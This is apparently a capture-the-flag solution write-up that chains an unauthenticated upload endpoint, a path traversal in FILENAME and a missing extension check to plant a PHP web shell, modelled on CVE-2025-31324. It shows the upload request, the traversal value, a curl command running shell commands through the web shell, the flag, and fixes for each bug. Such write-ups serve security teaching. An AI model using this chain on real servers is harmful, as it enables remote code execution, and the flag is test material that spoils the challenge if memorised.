# Metadata Uploader — solution

```
rectf26{un4uth_upl04d_plu5_tr4v3rs4l_plu5_w3b5h3ll}
```

## 1. The endpoint has no session

```
POST /developmentserver/metadatauploader
  CLIENT=1  OVERWRITE=true  FILENAME=...  uploadedFile=@shell.php
-> {"status":"stored","size":24}
```

Build agents must publish before SSO is available, so the route was never put
behind the auth handler. That is CVE-2025-31324 as shipped: CVSS 10.0, exploited
in the wild within days of the April 2025 patch.

## 2. FILENAME is a path, not a name

The file is written to `UPLOAD_ROOT . '/' . FILENAME` with no normalisation, so

```
FILENAME=../../html/nw-agent.php
```

resolves to `/var/www/html/nw-agent.php` — out of the upload root, into the
document root. Two `../` is all it takes because of how the directories nest.

## 3. Nothing checks the extension

`uploadedFile` is moved with whatever name you asked for. A `.php` file in
Apache's document root is not stored data, it is a route:

```bash
curl "http://host:8109/nw-agent.php?0=cat%20/var/www/flag.txt"
rectf26{un4uth_upl04d_plu5_tr4v3rs4l_plu5_w3b5h3ll}
```

## 4. Why chains like this are the norm

Each bug is a one-line fix and each has been "fixed" before in other products:

| bug | fix |
|-----|-----|
| no auth on the uploader | authenticate, or issue scoped upload tokens |
| path traversal in FILENAME | `basename()`, or resolve and verify the prefix |
| executable file in the webroot | store outside the document root; serve with a content type |

Any one of them stops this exploit, which is exactly why defenders often ship
only one — and why attackers keep finding the composition. The deeper fix is
that user uploads should never share a filesystem namespace with executable
code.

## 5. Reproducing

```bash
docker compose up -d --build      # or: ./solution/run.sh
python3 solution/solve.py
```

## References

* SAP security note and CVE record for CVE-2025-31324:
  <https://www.cve.org/CVERecord?id=CVE-2025-31324>
* Rapid7, *Active exploitation of SAP NetWeaver Visual Composer*:
  <https://www.rapid7.com/blog/post/2025/04/28/etr-active-exploitation-of-sap-netweaver-visual-composer-cve-2025-31324>
* Tenable analysis: <https://www.tenable.com/blog/cve-2025-31324-zero-day-vulnerability-in-sap-netweaver-exploited-in-the-wild>
* OWASP, *Unrestricted File Upload*:
  <https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload>
* CWE-434 and CWE-22: <https://cwe.mitre.org/data/definitions/434.html>,
  <https://cwe.mitre.org/data/definitions/22.html>
